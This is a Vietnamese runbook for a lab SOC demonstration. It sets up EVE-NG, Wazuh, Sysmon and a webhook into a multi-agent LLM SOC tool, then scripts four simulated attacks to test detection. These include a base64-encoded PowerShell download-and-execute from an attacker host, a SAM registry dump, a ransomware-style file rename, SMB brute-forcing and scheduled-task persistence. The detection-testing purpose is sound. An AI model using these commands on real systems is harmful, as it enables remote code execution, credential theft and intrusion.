# Runbook Triển Khai Demo EVE-NG + Wazuh OVA (`172.16.65.143`) -> `TLCN_MULTI_AGENT`

## 1. Bảng Quy Hoạch IP & Topo Thực Tế (`/demo.unl`)

Topo lab 4 node đang vận hành trên EVE-NG (`172.16.65.128`):
`Net (pnet0)` ↔ `R5 (e0/1)` | `R5 (e0/2)` ↔ `Linux (e0)` | `R5 (e0/0)` ↔ `R3 (e0/0)` | `R3 (e0/2)` ↔ `Win1 (e0)`

| Thiết bị | Interface | IP / Subnet | Gateway | Ghi chú |
|---|---|---|---|---|
| **Host (`TLCN_MULTI_AGENT`)** | `vmnet8` | `172.16.65.1/24` | — | Webhook `:8000`, Dashboard `:8501`, Ollama `127.0.0.1:11434` |
| **VMware NAT Gateway** | `vmnet8` | `172.16.65.2/24` | Internet | Gateway `vmnet8` |
| **EVE-NG VM** | `pnet0` (`Cloud0`) | `172.16.65.128/24` | `172.16.65.2` | Node `Net` trên lab dùng `Management(Cloud0)` |
| **Wazuh Manager OVA** | `eth0` | `172.16.65.143/24` | `172.16.65.2` | Cổng `1514`, `1515`, `443` OPEN; Agent `Win1` = `ID 002` |
| **Router `R5`** | `e0/1` (`Net`) | `172.16.65.50/24` | `172.16.65.2` | `ip nat outside` |
| **Router `R5`** | `e0/0` (`R3`) | `192.168.10.1/24` | — | `ip nat inside` (LAN `Win1`) |
| **Router `R5`** | `e0/2` (`Linux`) | `203.0.113.1/24` | — | `ip nat inside` (Attacker net — giữ nguyên IP `203.0.113.10`) |
| **Switch `R3`** | `e0/0`, `e0/2` | Layer 2 (VLAN 1) | — | Access phẳng |
| **`Win1` (Victim)** | `e0` (`Ethernet`) | `192.168.10.10/24` | `192.168.10.1` | DNS `8.8.8.8` · Wazuh Agent `4.14.9` + Sysmon + FIM `C:\Demo_Data` |
| **`Linux` (Attacker)** | `e0` (`eth0`) | `203.0.113.10/24` | `203.0.113.1` | DNS `8.8.8.8` · HTTP C2 `/tmp/c2/stage.ps1` cổng `8080` |

---

## 2. Giai đoạn 2 — Cấu hình Mạng trên EVE-NG

### 2.1. Router `R5` (Cisco IOS/IOL)
```cisco
enable
configure terminal
hostname R5

interface e0/1
 description TO_NET_VMNET8
 ip address 172.16.65.50 255.255.255.0
 ip nat outside
 no shutdown

interface e0/0
 description TO_LAN_WIN1
 ip address 192.168.10.1 255.255.255.0
 ip nat inside
 no shutdown

interface e0/2
 description TO_ATTACKER_LINUX
 ip address 203.0.113.1 255.255.255.0
 ip nat inside
 no shutdown

ip route 0.0.0.0 0.0.0.0 172.16.65.2

access-list 10 permit 192.168.10.0 0.0.0.255
access-list 10 permit 203.0.113.0 0.0.0.255
ip nat inside source list 10 interface e0/1 overload

end
write memory
```

### 2.2. Switch `R3` (Cisco IOL L2)
```cisco
enable
configure terminal
hostname R3
interface range e0/0, e0/2 - 3
 switchport mode access
 switchport access vlan 1
 spanning-tree portfast
 no shutdown
end
write memory
```

### 2.3. Trên `Win1` (PowerShell Run as Administrator)
Thay `"Ethernet"` bằng tên card mạng thực tế nếu khác (`Get-NetAdapter`):
```powershell
New-NetIPAddress -InterfaceAlias "Ethernet" -IPAddress 192.168.10.10 -PrefixLength 24 -DefaultGateway 192.168.10.1
Set-DnsClientServerAddress -InterfaceAlias "Ethernet" -ServerAddresses 8.8.8.8

# Mở SMB/WinRM/ICMP trong lab để demo Brute-force & kiểm tra kết nối
Enable-NetFirewallRule -DisplayGroup "File and Printer Sharing"
Enable-PSRemoting -Force
```

### 2.4. Trên `Linux` (Attacker)
```bash
sudo ip addr flush dev eth0
sudo ip addr add 203.0.113.10/24 dev eth0
sudo ip link set eth0 up
sudo ip route replace default via 203.0.113.1
echo "nameserver 8.8.8.8" | sudo tee /etc/resolv.conf

# Payload HTTP C2 vô hại cho Kịch bản 1
mkdir -p /tmp/c2
echo 'Write-Output "SOC Demo Beacon OK"' > /tmp/c2/stage.ps1
```

### 2.5. Kiểm chứng GĐ2 (chạy trên `Win1`)
```powershell
ping 203.0.113.10
ping 172.16.65.143
Test-NetConnection 172.16.65.143 -Port 1514
Test-NetConnection 172.16.65.143 -Port 1515
```

---

## 3. Giai đoạn 3 — Cài Wazuh Agent `4.14.9` + Sysmon + FIM trên `Win1`

### 3.1. Cài Wazuh Agent (PowerShell Admin)
```powershell
Invoke-WebRequest -Uri https://packages.wazuh.com/4.x/windows/wazuh-agent-4.14.9-1.msi -OutFile $env:TEMP\wazuh-agent.msi
msiexec.exe /i $env:TEMP\wazuh-agent.msi /q WAZUH_MANAGER='172.16.65.143' WAZUH_AGENT_NAME='Win1' WAZUH_REGISTRATION_SERVER='172.16.65.143'
NET START WazuhSvc
```

### 3.2. Cài Sysmon + bật Event Log cần thiết (PowerShell Admin trên `Win1`)
```powershell
mkdir C:\Sysmon -Force | Out-Null
Invoke-WebRequest -Uri https://live.sysinternals.com/Sysmon64.exe -OutFile C:\Sysmon\Sysmon64.exe
Invoke-WebRequest -Uri https://raw.githubusercontent.com/SwiftOnSecurity/sysmon-config/master/sysmonconfig-export.xml -OutFile C:\Sysmon\sysmonconfig.xml
C:\Sysmon\Sysmon64.exe -accepteula -i C:\Sysmon\sysmonconfig.xml

# Bật Audit Logon Failure & PowerShell Script Block Logging (Event ID 4625 & 4104)
auditpol /set /subcategory:"Logon" /success:enable /failure:enable
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f
mkdir C:\Demo_Data -Force | Out-Null
```

### 3.3. Bổ sung vào `C:\Program Files (x86)\ossec-agent\ossec.conf`
1. Thêm trước thẻ `</ossec_config>`:
```xml
<localfile>
  <location>Microsoft-Windows-Sysmon/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
<localfile>
  <location>Microsoft-Windows-PowerShell/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
```
2. Thêm `<directories realtime="yes">C:\Demo_Data</directories>` vào trong block `<syscheck>` để bật **FIM realtime** cho kịch bản Ransomware.
3. Khởi động lại Agent:
```powershell
Restart-Service WazuhSvc
```

---

## 4. Giai đoạn 4 — Deploy Webhook Integration lên Wazuh OVA (`172.16.65.143`)

Chạy từ máy Host (`/home/nam/Desktop/TLCN_Nam/TLCN_MULTI_AGENT`):
```bash
scp scripts/eve_demo/custom-soc-webhook.py wazuh-user@172.16.65.143:/tmp/custom-soc-webhook.py
scp scripts/eve_demo/local_rules.xml wazuh-user@172.16.65.143:/tmp/local_rules.xml
```

Trên shell của **Wazuh OVA (`172.16.65.143`)**:
```bash
sudo mv /tmp/custom-soc-webhook.py /var/ossec/integrations/custom-soc-webhook.py
sudo chown root:wazuh /var/ossec/integrations/custom-soc-webhook.py
sudo chmod 750 /var/ossec/integrations/custom-soc-webhook.py

sudo cp /var/ossec/etc/rules/local_rules.xml /var/ossec/etc/rules/local_rules.xml.bak 2>/dev/null || true
sudo mv /tmp/local_rules.xml /var/ossec/etc/rules/local_rules.xml
sudo chown root:wazuh /var/ossec/etc/rules/local_rules.xml
sudo chmod 660 /var/ossec/etc/rules/local_rules.xml
```

Mở `/var/ossec/etc/ossec.conf` (`sudo nano /var/ossec/etc/ossec.conf`), thêm vào trước `</ossec_config>`:
```xml
<integration>
  <name>custom-soc-webhook.py</name>
  <hook_url>http://172.16.65.1:8000/api/v1/webhooks/wazuh</hook_url>
  <api_key>soc-demo-secret-2026</api_key>
  <level>7</level>
  <alert_format>json</alert_format>
</integration>
```
*(Ghi chú: Host SOC nhận webhook qua `/api/v1/webhooks/wazuh` hoặc `/api/v1/wazuh-alert`.)*

Kiểm tra XML rules + khởi động lại Manager:
```bash
sudo /var/ossec/bin/wazuh-analysisd -t
sudo systemctl restart wazuh-manager
```

Khởi chạy hệ thống SOC trên Host và kiểm chứng kết nối từ Wazuh OVA:
```bash
# Trên Host:
cd /home/nam/Desktop/TLCN_Nam/TLCN_MULTI_AGENT
.venv/bin/python run_live_soc.py

# Trên Wazuh OVA (phải trả HTTP 200):
curl -i http://172.16.65.1:8000/api/v1/health
```

---

## 5. Giai đoạn 5 — Kịch bản Demo Trước Hội Đồng (12–15 phút)

### 5.0. Checklist chuẩn bị 2 phút trước khi bắt đầu
1. Trên **EVE-NG**: kiểm tra cả 4 node (`R5`, `R3`, `Linux`, `Win1`) đều đang chạy; trên **Wazuh OVA**, `Win1 (ID 002)` ở trạng thái **`Active`**.
2. Trên **`Linux (203.0.113.10)`**: giữ cửa sổ HTTP C2 đang chạy:
   ```bash
   cd /tmp/c2 && python3 -m http.server 8080
   ```
3. Trên **Host (`172.16.65.1`)**: chạy `.venv/bin/python run_live_soc.py` và mở sẵn 3 màn hình:
   - Dashboard: `http://127.0.0.1:8501`
   - Kênh Discord nhận Webhook Embed
   - Hộp thư Gmail nhận báo cáo HTML + `.docx` / `.md`
4. **Nhịp chạy giữa các kịch bản:** Chờ **45–60 giây** giữa mỗi kịch bản để tránh cửa sổ gộp burst (`WAZUH_WEBHOOK_BURST_COALESCE_SECONDS=20` / `DEDUP=45s`) gộp 2 kịch bản khác loại thành cùng 1 sự cố, giúp Hội đồng quan sát rõ từng báo cáo riêng biệt.

---

### Kịch bản 1 (3 phút): Fileless PowerShell Base64 & Kết nối C2 (`Win1` ↔ `Linux`)
- **Mục tiêu trình diễn:** Giải mã Base64 tự động (`decoded_command`), điều tra song song **CTI + RCA** qua LangGraph, bắt IP ngoại lai `203.0.113.10`, đưa **Trigger Evidence** lên đầu báo cáo.
- **Lệnh chạy trên `Win1` (PowerShell):**
  ```powershell
  $cmd = 'IEX (New-Object Net.WebClient).DownloadString("http://203.0.113.10:8080/stage.ps1")'
  $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
  powershell.exe -NoProfile -EncodedCommand $b64
  ```
- **Wazuh Rule:** `Rule 100101` (Level 11, `T1059.001`, `T1105`) + `Rule 100107` (`T1071.001`).
- **Điểm nhấn:**
  - Tiêu đề/Subject rõ: `Endpoint Malware & C2 Reverse Shell (Rule 100101 · powershell.exe)` (không lặp `[HIGH] [HIGH]`).
  - Khối **Trigger Evidence** hiện chuỗi lệnh sau giải mã + `203.0.113.10:8080/stage.ps1`.
  - Đề xuất `BLOCK_IP 203.0.113.10`, `KILL_PROCESS powershell.exe` ở chế độ **Advisory-Only (chờ HITL)**; **Gate 8B** nhắc kiểm chứng ngắt kết nối tới `203.0.113.10` & kiểm tra AMSI/Script Block log.

---

### Kịch bản 2 (2.5 phút): Trích xuất Thông tin Xác thực — SAM Dump (`Win1`)
- **Mục tiêu trình diễn:** Phân biệt **Credential Dumping** với Malware/C2, không gán nhầm `Spearphishing / Office Macro`, và nâng đúng **Confidentiality = Cao (High)**.
- **Lệnh chạy trên `Win1` (PowerShell Run as Administrator):**
  ```powershell
  reg save HKLM\SAM C:\Demo_Data\sam.bak /y
  ```
- **Wazuh Rule:** `Rule 100102` (Level 12, `T1003.001`, `T1003.002`).
- **Điểm nhấn:**
  - Phân loại riêng: `OS Credential Dumping (SAM/LSASS) (Rule 100102 · reg.exe)`, vector `Local Credential Dumping Execution`.
  - **Mục 6 (CIA):** Bảo mật (**Confidentiality**) ở mức **Cao (High)**.
  - **Mục 8B & 9B:** Gate 4 nhắc xóa tệp dump `sam.bak` & xoay vòng mật khẩu; bảng CAPA đề xuất bật **LSA Protection (`RunAsPPL`) & Credential Guard**.

---

### Kịch bản 3 (2.5 phút): Mô phỏng Ransomware Mã hóa Tệp (`C:\Demo_Data`) + FIM Realtime (`Win1`)
- **Mục tiêu trình diễn:** Giám sát toàn vẹn tệp realtime (**Wazuh FIM**), đánh giá đúng **Integrity = Cao (High)** và sinh kế hoạch phòng ngừa Ransomware riêng.
- **Lệnh chạy trên `Win1` (PowerShell — chỉ thao tác trong `C:\Demo_Data`):**
  ```powershell
  "Tai lieu tai chinh Q4 demo" | Out-File C:\Demo_Data\bao_cao_q4.txt -Encoding utf8
  Rename-Item C:\Demo_Data\bao_cao_q4.txt C:\Demo_Data\bao_cao_q4.txt.locked -Force
  "ALL FILES ENCRYPTED - DEMO ONLY" | Out-File C:\Demo_Data\README_RESTORE.txt -Encoding utf8
  ```
- **Wazuh Rule:** `Rule 100106` (Level 10, `T1486`).
- **Điểm nhấn:**
  - Phân loại riêng: `Ransomware & Destructive File Encryption (Rule 100106 ...)`.
  - **Mục 6 (CIA):** Toàn vẹn (**Integrity**) mức **Cao (High)** kèm tệp `C:\Demo_Data\bao_cao_q4.txt.locked`.
  - **Mục 8B & 9B:** Gate 4 nhắc kiểm tra bản sao lưu ngoại tuyến & dừng tiến trình mã hóa; CAPA đề xuất **Immutable Backup + Controlled Folder Access + bảo vệ VSS**.

---

### Kịch bản 4 (2.5 phút): Brute-Force SMB Xuyên Router (`Linux 203.0.113.10` → `Win1 192.168.10.10`)
- **Mục tiêu trình diễn:** Lưu lượng tấn công đi xuyên **R5 → R3 → Win1**, phân loại nhóm **xác thực mạng** khác hẳn 3 kịch bản trên.
- **Lệnh chạy trên `Linux (203.0.113.10)`:**
  ```bash
  for i in $(seq 1 8); do
    smbclient -L //192.168.10.10 -U Administrator%WrongPass$i >/dev/null 2>&1 || true
  done
  ```
- **Wazuh Rule:** `Rule 60122` / `60204` (`T1110`).
- **Phương án dự phòng nhanh trên `Win1`** (nếu máy `Linux` chưa có `smbclient`):
  ```powershell
  schtasks /create /tn "SOC_Demo_Updater" /tr "powershell.exe -NoP -c exit" /sc daily /f
  ```
  *(Kích hoạt `Rule 100104` — `Persistence & Scheduled Task Abuse`.)*
- **Điểm nhấn:** Mở hộp thư Gmail & Discord cạnh nhau cho Hội đồng thấy **4 tiêu đề, 4 card Trigger Evidence, 4 phân tích CIA/RCA/Gate 8B/CAPA khác biệt hoàn toàn**.

---

### Giai đoạn 5.5 (3 phút): Dashboard, SOC Copilot (PI Active Mode) & Báo cáo NIST
1. Trên Dashboard (`http://127.0.0.1:8501`):
   - Xem **Mục 1 (Kim tự tháp ngược)** với nhận định LLM & Trigger Evidence ở đầu trang.
   - Xem bảng đo độ trễ thực (`perf_counter`: `T_triage`, `T_advisory`, `T_report`, bảng độ trễ từng agent chứng minh **CTI + RCA chạy song song**).
   - Tải xuống báo cáo **`.docx`** / **`.md`** chuẩn 9 mục NIST SP 800-61.
2. Truy vấn trực tiếp trên **SOC Copilot (PI Active Mode)**:
   > *"Tóm tắt chuỗi tấn công từ IP 203.0.113.10 trên Win1, giải thích lệnh PowerShell đã giải mã và so sánh mức độ rủi ro với sự cố dump SAM gần nhất."*
3. Điểm nhấn kiến trúc khi Hội đồng đặt câu hỏi:
   - **Grounding Validator (Chống bịa đặt):** Tự kiểm tra IP, mã MITRE, số tiền so với bằng chứng thật trong `IncidentState`.
   - **4-Tier Anti-Rate-Limit LLM Router:** Xoay vòng đa key Gemini × 3 nhóm model → Secondary Cloud → Local Ollama (`qwen2.5:1.5b`) → Deterministic-CoT, đảm bảo hệ thống không chết giữa buổi demo.

---

## 6. Dọn Dẹp Nhanh Sau Demo (30 giây)

Trên `Win1` (PowerShell):
```powershell
Remove-Item C:\Demo_Data\sam.bak, C:\Demo_Data\bao_cao_q4.txt.locked, C:\Demo_Data\README_RESTORE.txt -Force -ErrorAction SilentlyContinue
schtasks /delete /tn "SOC_Demo_Updater" /f 2>$null
```
